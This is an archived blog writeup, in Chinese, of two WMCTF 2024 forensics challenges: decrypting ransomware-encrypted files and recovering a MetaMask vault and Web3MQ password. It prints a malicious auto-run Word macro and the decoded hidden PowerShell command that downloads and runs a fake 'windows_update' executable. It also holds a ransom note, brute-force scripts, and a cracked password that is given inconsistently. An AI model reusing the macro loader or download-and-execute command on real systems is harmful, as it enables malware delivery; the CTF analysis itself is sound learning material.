---
title: WMCTF 2024 Forensics Writeup
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2024/12/wmctf-2024-forensics-writeup
published_at: '2024-12-02'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- Forensics
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:9fc8bd6af20a3145eb195f2ec06ffe34d9a89842cc416ee07825183a5ab0da54
---

> **原文标题**：WMCTF 2024 Forensics Writeup
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2024/12/wmctf-2024-forensics-writeup>
> **发布日期**：2024-12-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

和队友努力拿下一血和二血, 伟大的 bquanman 和 crazyman,挺感叹的,去年爆 0 今年终于能写几题

![image.png](./images/01.webp)

## Party Time

拿到 ad1 文件和 raw 文件,先对 ad1 文件进行取证

![image.png](./images/02.webp)

docm 文件直接丢到微步去执行一下得到 vba 源代码

![image.png](./images/03.webp)

```vb
Private Sub Document_Open()
    Dim p As DocumentProperty
    Dim decoded As String
    Dim byteArray() As Byte
    For Each p In ActiveDocument.BuiltInDocumentProperties
        If p.Name = "Comments" Then
            byteArray = test(p.Value)
            decoded = ""
            For i = LBound(byteArray) To UBound(byteArray)
                decoded = decoded & Chr(byteArray(i) Xor &H64)
            Next i
            Shell (decoded)
            End If
    Next
End Sub

Function test(hexString As String) As Byte()
    Dim lenHex As Integer
    lenHex = Len(hexString)
    Dim byteArray() As Byte
    ReDim byteArray((lenHex \ 2) - 1)
    Dim i As Integer
    Dim byteValue As Integer

    For i = 0 To lenHex - 1 Step 2
        byteValue = Val("&H" & Mid(hexString, i + 1, 2))
        byteArray(i \ 2) = byteValue
    Next i

    test = byteArray
End Function
```

该脚本功能是提取 comments 属性的隐藏的信息然后异或 `0x64` 并执行解码后的命令,解密后代码如下,在这里把脚本改成 vbs 可运行的

```vb
DecryptAndExecute()

Sub DecryptAndExecute()
    Dim hexString
    Dim decoded
    Dim byteArray

    hexString = "140b130116170c0108084a011c01444913440c0d0000010a444c0a0113490b060e01071044371d171001094a2a01104a33010627080d010a104d4a200b130a080b0500220d08014c430c1010145e4b4b555d564a55525c4a5654534a555e5c545c544b130d0a000b13173b1114000510013b56545650545c55574a011c01434840010a125e100109144f434b130d0a000b13173b1114000510013b56545650545c55574a011c01434d5f37100516104934160b070117174440010a125e10010914434b130d0a000b13173b1114000510013b56545650545c55574a011c0143"

    byteArray = test(hexString)
    decoded = ""

    For i = LBound(byteArray) To UBound(byteArray)
        decoded = decoded & Chr(byteArray(i) Xor &H64)
    Next

    WScript.Echo decoded

End Sub

Function test(hexString)
    Dim lenHex
    lenHex = Len(hexString)
    Dim byteArray()
    ReDim byteArray((lenHex \ 2) - 1)
    Dim i
    Dim byteValue

    For i = 0 To lenHex - 1 Step 2
        byteValue = "&H" & Mid(hexString, i + 1, 2)
        byteArray(i \ 2) = CByte(byteValue)
    Next

    test = byteArray
End Function

powershell.exe -w hidden (new-object System.Net.WebClient).DownloadFile('http://192.168.207.1:8080/windows_update_20240813.exe',$env:temp+'/windows_update_20240813.exe');Start-Process $env:temp'/windows_update_20240813.exe'
```

还找到了一个 `readme.txt`

```
Hi, since you are reading this it means you have been hacked.

In addition to encrypting your files, deleting backups, we also downloaded confidential information.

Here's what you shouldn't do:

1. Contact the police, fbi or other authorities before the end of our deal

2. Contact the recovery company so that they would conduct dialogues with us. (This can slow down the recovery, and generally put our communication to naught)

3. Do not try to decrypt the files yourself!!! This can lead to the impossibility of their decryption.

4. Keep us for fools)

We will also stop any communication with you, and continue DDoS, calls to employees and business partners.

In a few weeks, we will simply repeat our attack and delete all your data from your networks, WHICH WILL LEAD TO THEIR UNAVAILABILITY!

Here's what you should do right after reading it:

1. If you are an ordinary employee, send our message to the CEO of the company, as well as to the IT department

2. If you are a CEO, or a specialist in the IT department, or another person who has weight in the company, you should contact us within 24 hours by email.

We are ready to confirm all our intentions regarding DDOS, calls, and deletion of the date at your first request.

Mails to contact us:

[email protected]
```

在 ad1 文件里面也找到了 `windows_update_20240813.exe`,发现是 go 逆向

![image.png](./images/04.webp)

`main_getDeviceKey` 这里用 `crypto_sha256_Sum256` 计算主机名的 SHA-256 作为 `devicekey`,那现在就是需要找到 `hostname`,ad1 文件里面没有找到那就 raw 文件查看,通过 envars 的 `computername` 可以拿到 `hostname` 然后就可以拿到 `devicekey`

![image.png](./images/05.webp)

![image.png](./images/06.webp)

然后这里也提到公私钥都在注册表的 `Software\\nothing` 路径,于是从 raw 文件注册表提取出来

```bash
python vol3.py -f memory.dmp windows.registry.printkey.PrintKey --recurse --key "SOFTWARE\nothing"
```

```
-----BEGIN RSA PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA3AF8PobdQ2mBxrGlCKJy
HoVJlTxQ/c7eJq9Y0xt2T/Pzllgc5U1RRoqZ5PftYcmfJvBALs1Jz7rgt5pUGL2y
PcxKgTWpxuVk5qMCwtKrKs14P8mjs77l+CZg5tLepJsSq8iNYp4sMWQpDd8hBlwk
PByJc4WjP/GzQ1WH5hglGHXeRBoCB94B0bcTnyaErncMCVWbrjqX6m/xXr3zTr3V
8X3pLfcAVl935/MyRUzbrCTieqTjokl/wDzNN54vsHEjKizywdGo0jbmUk6CLe0i
8JLExsjRfPkLQG/Nvq8tpJj6crNMFTVJKSalcNJQuznKmD9vJ8RYf46rnk+gUPOb
7QIDAQAB
-----END RSA PUBLIC KEY-----
```

```
-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEA0WudoQ2mgYalJ2LKLzxeqVydTdteAQkdllvhu/jh7+pCTvUJ
uNMJEdSFphVAIp53BBuGVp0xwSav8hbffHX+Fdn7ZRN0YecgDtPA3Pd3y9jcutVZ
yes8Wjbpt6qTD+ITl1nPsKqsB2Ry1BhFYWBC8+2YniKQqb4UE3Kr7LE78Tb8ABp9
epe4AMguNHlgdC97DpJ5R7/esRjMey/NWdFXN1LsQYCn9/UGwVhLG3gmPn200XE6
KLjXRijrN23lwpDw88J7pfJCbfh/jgpoe91Rmq/ADs4mwhXcNRafmsNixCj/Zwcr
3ANPuTNOKmH6IaPWg410O+1q2noV67cLi/NrIQIDAQABAoIBAQCuljT3S1YArauJ
xkYgUwfn0Zoiijs4Sc0syLTL7JUPWhClmorcVrM89hvlddneApXeCsRX+Py9te8A
uCjgrc2BkhSPE0T3SaPkOIyUqopomwaJi8wrFb1eyGDYCZBIsYT7rJgFBIQeNZO1
VfahU4r9qJqPWumXWSuLexHxZWA/msByzrijZIP5ufeuIzCNLV6yOPOhSMIHCA3s
hOjOQsW76q+fVIGAR8qHFj/Ee02ta4engXEhBWa5Y7pLqtihHdZIcn0KRxx3+Ev5
kJhBMIPazdneQ/KiP5wzkdSYoTf9+hLjYGQu6A3T2GqzrOvlsd6gNfq/WlrKzIa6
P7wqXhhBAoGBANmHWpnPUZvR0LXLMi8n+zE7FWhtVI5eZltpVou1XefYt6/LZLv9
/pSQCZRRwqUQTjFWOKcg+H2rRdKVc7h/fySXDlmUkE9Ep4REqAAMEGRQKRUJrq2D
KiNq7E08dZpoAiaH4PaZKMsuubxpJX3WSTkLVXnusN0TObCibjnKk2mdAoGBAPZ1
J6roXjv6f4N3+i/aUUh/UaGlJuhqyi8ALiI7+9dIVrKyU8ULjjnlb3F8Mg4n8FQb
AxTAnN9HvDBYLwwWo48yD7zzNPlxwF3rEiUuZ8BjUGMuN1QIPT0wSDvKjOdOoQFB
HkNu/Ysjfp4paET0foYRzu62eAzh9mAegM9PHKJVAoGASudf3EzWViiGjML+cdx7
k7U7puzWy/tXlayNH6iBQH+QqNkJw+4vRqrekZMhykL2GekNswcYafWbImtSILrO
ZiQZzeDpXFJQuKwHiZSd5Fzx+IuP+bGLxgxgeCwUdunPq8LoRSHyORzK2kT+ovkx
15G+ijEV99pR6C/WctH9tsUCgYAVlP7LRZvy7qW58oizJhAWJCgW2qqEkc1wvjhM
ASq1mH0XGuyhBbkHsuLGclTDzpWKF+92IsPZ/aMqLJ66FUVvZbfhGP8blO1+i/ZD
0UN+onPIq6RmtG4AbLj2m28pVkZdIMGwsAh95bbRzNh3qV1nCiov10S+BA+aLTGk
dc4RHQKBgBPT6/JmHGe6MqbEfnu7H0FyubseQ5B5bsWrw9xX0gVwjDV6iiTnqLT0
lD5qVyb4nGAcaqn7Wm3Hoykom6x7CnueBHY7HHGq21bvTOQv/aC59mZxpPaDEMUR
eROsDq1jsfYVTBwpUDoWP7yRAv5tiUHU0BtjwlozyfvgJOIpjTMg
-----END RSA PRIVATE KEY-----
```

然后后面的几个加密的函数逻辑就很清晰就那样,是 `RSA-OAEP` 加密,然后就可以写解密脚本了,发现有一个可有可无的 `label`,于是再去看 `main_main` 函数发现了 `devicekey` 需要用于加密

![image.png](./images/07.webp)

那就直接尝试 `devicekey` 作为 `label`,然后就是写脚本

```go
package main

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/pem"
	"fmt"
	"io/ioutil"
)

func getDeviceKey() []byte {
	hostname := "DESKTOP-8KRF7H0"

	hash := sha256.New()
	hash.Write([]byte(hostname))
	return hash.Sum(nil)
}

func main() {
	privateKey, err := loadPrivateKey("./privatekey.pem")
	if err != nil {
		return
	}

	deviceKey := getDeviceKey()

	encryptedData, err := ioutil.ReadFile("./flag.rar")
	if err != nil {
		return
	}

	decryptedData, err := decryptRSAOAEP(privateKey, encryptedData, deviceKey)
	if err != nil {
		return
	}

	err = ioutil.WriteFile("./decrypted_file.rar", decryptedData, 0644)
	if err != nil {
		return
	}

	fmt.Println("文件解密成功，保存为 decrypted_file.rar")
}

func loadPrivateKey(filename string) (*rsa.PrivateKey, error) {
	privateKeyBytes, err := ioutil.ReadFile(filename)
	if err != nil {
		return nil, err
	}

	block, _ := pem.Decode(privateKeyBytes)
	if block == nil || block.Type != "RSA PRIVATE KEY" {
		return nil, fmt.Errorf("无效的私钥文件")
	}

	privateKey, err := x509.ParsePKCS1PrivateKey(block.Bytes)
	if err != nil {
		return nil, err
	}

	return privateKey, nil
}

func decryptRSAOAEP(privateKey *rsa.PrivateKey, ciphertext []byte, label []byte) ([]byte, error) {
	hash := sha256.New()

	decryptedData, err := rsa.DecryptOAEP(hash, rand.Reader, privateKey, ciphertext, label)
	if err != nil {
		return nil, err
	}

	return decryptedData, nil
}
```

## metasecret

题目名就具有深意了,metamask&secret,如果一开始没想到不妨看看 ad1 镜像可以发现`documents`文件夹里的`passwords.txt`以及`appdata/roaming`中的火狐浏览器数据

![image.png](./images/08.webp)

有 `metamask` 和 `web3mq` 内容结合题目描述也暗示了这题其实是区块链取证,搜索大致的内容找到了
<https://medium.com/coinmonks/lost-metamask-wallet-the-forensic-way-c1871c3768f3>
然后可以在 `~/AppData/Roaming/Mozilla/Firefox/Profiles/jawk8d8g.default-release/storage/default/` 下找到安装的所有插件,经过简单的尝试即可确认目标插件id是 `654e5b4f-4a65-4e1a-9b58-51733b6a2883`,然后去找文件夹中的 idb 文件,最后找到一个带有数字名称的二进制文件 `moz-extension+++654e5b4f-4a65-4e1a-9b58-51733b6a2883^userContextId=4294967295/idb/3647222921wleabcEoxlt-eengsairo.files/492`

![image.png](./images/09.webp)

然后经过搜索得知可以用 snappy-fox 工具进行更好的数据恢复
<https://github.com/berdav/snappy-fox>
于是这里就可以用该工具恢复，然后呢可以直接搜索 vault 字符串然后可以得到下面的这段数据

```
{"data":"WT5WJKyy+Ol+hgVsSKViRytzII2INhhftI5RJlgvuNuLx/MxDXMZtaIxfNeC/7LnvcfgitrTcQCQBh5ULv8AemL6SFSjzcACNrlCRIcppYmUFuMp6clW7nUi+My0Rj521yd/kwmLuHNToIRiACSezzLAWHkLXnZuvtDX2zyRvISZ0AQBseFXBecB0xKa0hcdoGsxBRBnK0vPvFf8b9TGfFAB7Qefh2O8GrFqzc40qX42gCgs+gVe0uq0A6SUSMKlwomMSfGQZJt6xfwMBZy8Or0kO0+D2Bjj0AgyIZaOeQ6S8IL/zcfO5Qi+gFaGpo6sGVOk1Yiu9+8enZvOuUW5IiIgydrzFKRixEMClAPa9MLDt3cksq52DxzorFLN8vYBqFY39DYQdSebg0HC6+Ww7XMz+b8FFKLqxLroar8F8IxP9WE1BHDIiT7mOcrUZnKW+W1Mmq6vbz+XuHmpz46OR8oD1KjwRVWV61qvTf7sg2H56fxbGrzjml89HATckwPrJ0cEwTAQcIkPZOA/DuuWsoHr6X6U4jYWJ+qwJFKYMIbwSWIdOmXKhb3kuJIS1YZzRCqHNJ0opudN6sRVOf/+nRp6wC4ww8LRTK1e1KTJ3aHdna7mIOJzMMO/0U0Gn9EDb4EMrK5XMzuZB0UaOR+9YmQaTUKGAQRNLVHMpdMgLQkVnxbZp4bIJiTRpXaKbIip+am9HAy4uq47vkY7ql72tQ5E4x9Ipkx4dKXF6ppiBBip6ag6QQ==","iv":"fPymLoml7KKyZ5wdqwylqg==","keyMetadata":{"algorithm":"PBKDF2","params":{"iterations":600000}},"salt":"xN8qVOAe6KF+JTti1cOyGNBNdSWTlumu1YQi2A4GcbU="}
```

也可以根据这个工具直接恢复
<https://github.com/JesseBusman/FirefoxMetamaskWalletSeedRecovery>
然后根据上文的方法可以找到这个解密的网站
<https://metamask.github.io/vault-decryptor/>
然后需要爆破，我这里选择 `metamask2hashcat` 进行爆破
参考该文章：[https://zgao.top/metamask从插件文件中恢复助记词/](https://zgao.top/metamask%E4%BB%8E%E6%8F%92%E4%BB%B6%E6%96%87%E4%BB%B6%E4%B8%AD%E6%81%A2%E5%A4%8D%E5%8A%A9%E8%AE%B0%E8%AF%8D/)
里面也有 `metamask2hashcat` 的脚本地址和 hashcat 的 26650 模块的链接,然后用 hashcat 爆破得到的 hash 得到 passwd 为 silversi

```
hashcat -m 26650 meta.txt passwords.txt
$metamask$xN8qVOAe6KF+JTti1cOyGNBNdSWTlumu1YQi2A4GcbU=$fPymLoml7KKyZ5wdqwylqg==$WT5WJKyy+Ol+hgVsSKViRytzII2INhhftI5RJlgvuNuLx/MxDXMZtaIxfNeC/7LnvcfgitrTcQCQBh5ULv8AemL6SFSjzcACNrlCRIcppYmUFuMp6clW7nUi+My0Rj521yd/kwmLuHNToIRiACSezzLAWHkLXnZuvtDX2zyRvISZ0AQBseFXBecB0xKa0hcdoGsxBRBnK0vPvFf8b9TGfFAB7Qefh2O8GrFqzc40qX42gCgs+gVe0uq0A6SUSMKlwomMSfGQZJt6xfwMBZy8Or0kO0+D2Bjj0AgyIZaOeQ6S8IL/zcfO5Qi+gFaGpo6sGVOk1Yiu9+8enZvOuUW5IiIgydrzFKRixEMClAPa9MLDt3cksq52DxzorFLN8vYBqFY39DYQdSebg0HC6+Ww7XMz+b8FFKLqxLroar8F8IxP9WE1BHDIiT7mOcrUZnKW+W1Mmq6vbz+XuHmpz46OR8oD1KjwRVWV61qvTf7sg2H56fxbGrzjml89HATckwPrJ0cEwTAQcIkPZOA/DuuWsoHr6X6U4jYWJ+qwJFKYMIbwSWIdOmXKhb3kuJIS1YZzRCqHNJ0opudN6sRVOf/+nRp6wC4ww8LRTK1e1KTJ3aHdna7mIOJzMMO/0U0Gn9EDb4EMrK5XMzuZB0UaOR+9YmQaTUKGAQRNLVHMpdMgLQkVnxbZp4bIJiTRpXaKbIip+am9HAy4uq47vkY7ql72tQ5E4x9Ipkx4dKXF6ppiBBip6ag6QQ==:silverli
```

然后就可以去解密可以得到

```
[{"type":"HD Key Tree","data":{"mnemonic":"acid happy olive slim crane avoid there cave umbrella connect rain vessel","numberOfAccounts":1,"hdPath":"m/44'/60'/0'/0"}},{"type":"Ledger Hardware","data":{"hdPath":"m/44'/60'/0'","accounts":[],"accountDetails":{},"bridgeUrl":"":false}}]
```

然后根据助记词恢复钱包,恢复之后需要继续去发现 idb 文件的内容,然后就可以发现其中的web3mq相关的消息,搜索后发现是一个链上通信的snap,在浏览器记录里面也有看到一个 `web3mq-snap` 的 `github` 源码地址和一个 `rpcurl` ,继续翻看 idb 的信息解密后可以看到下面的信息

```
Signing this message will allow this app to decrypt messages in the Web3MQ protocol for the following address: 0xd1abc6113bda0269129c0faa2bd0c9c1bb512be6. This won't cost you anything.

If your Web3MQ wallet-associated password and this signature is exposed to any malicious app, this would result in exposure of Web3MQ account access and encryption keys, and the attacker would be able to read your messages.

In the event of such an incident, don't panic. You can call Web3MQ's key revoke API and service to revoke access to the exposed encryption key and generate a new one!

Nonce: Mzk2ZDBiNTVmZjkyMGRkYTVkNTFjMTQ3ODU4YTM1NDc4ZGE1NjExMTllYmRiYWE4MzQyM2M3YzI=
```

然后发现这里是做了签名的操作,其实就可以猜测最后的目的是要去连接 `web3mq-snap`，
<https://github.com/Generative-Labs/Web3MQ-Snap>
<https://web3mq-snap-demo.pages.dev/>

![image.png](./images/10.webp)

然后去查看源码发现
<https://github.com/Generative-Labs/Web3MQ-Snap/blob/fc18f84e653070f8914f5058ab870a6ef04d3ee8/packages/snap/src/register/index.ts>
可以知道 nonce 的生成规则为

```ts
    const keyMSG = `${did_type}:${did_value}${keyIndex}${password}`;

    const magicString = Uint8ToBase64String(
      new TextEncoder().encode(sha3_224(`$web3mq${keyMSG}web3mq$`)),
    );

sha3_224(`$web3mq${did_type}:${did_value}${keyIndex}${password}web3mq$`)
```

然后可以根据已知信息把其他的部分填充,钱包地址是 `0xd1abc6113bda0269129c0faa2bd0c9c1bb512be6`,最后发现未知的就 `password` 于是直接爆破

```
did_value = 0xd1abc6113bda0269129c0faa2bd0c9c1bb512be6
did_type   = eth
keyIndex = 1
keyMSG = eth:0xd1abc6113bda0269129c0faa2bd0c9c1bb512be61{password}
magicString = Mzk2ZDBiNTVmZjkyMGRkYTVkNTFjMTQ3ODU4YTM1NDc4ZGE1NjExMTllYmRiYWE4MzQyM2M3YzI=
```

于是写个脚本爆破连接密码

```js
const fs = require('fs');
const { sha3_224 } = require('js-sha3');
const { TextEncoder } = require('util');

function Uint8ToBase64String(uint8Array) {
    return Buffer.from(uint8Array).toString('base64');
}

function generateMagicString(password) {
    const did_type = 'eth';
    const did_value = '0xd1abc6113bda0269129c0faa2bd0c9c1bb512be6';
    const keyIndex = 1;
    const keyMSG = `${did_type}:${did_value}${keyIndex}${password}`;

    const hash = sha3_224(`$web3mq${keyMSG}web3mq$`);
    const encoded = new TextEncoder().encode(hash);
    const magicString = Uint8ToBase64String(encoded);

    return magicString;
}

function bruteForcePassword(filePath, targetMagicString) {
    const passwords = fs.readFileSync(filePath, 'utf8').split('\n');

    for (const password of passwords) {
        const trimmedPassword = password.trim();

        if (trimmedPassword) {
            const magicString = generateMagicString(trimmedPassword);
            console.log(`Trying password: ${trimmedPassword} => Generated magicString: ${magicString}`);

            if (magicString === targetMagicString) {
                console.log(`Password found: ${trimmedPassword}`);
                return;
            }
        }
    }

    console.log('No matching password found');
}

const targetMagicString = 'Mzk2ZDBiNTVmZjkyMGRkYTVkNTFjMTQ3ODU4YTM1NDc4ZGE1NjExMTllYmRiYWE4MzQyM2M3YzI=';
const passwordFilePath = './passwords.txt';
bruteForcePassword(passwordFilePath, targetMagicString);

Password found: stanley1
```

于是就到了连接 `rpcurl` 的时候(卡就一直连,总能连上的),最后在 `Followers` 列表刷新一下就能看到

![image.png](./images/11.webp)

官方 writeup : <https://zysgmzb.club/index.php/archives/323>
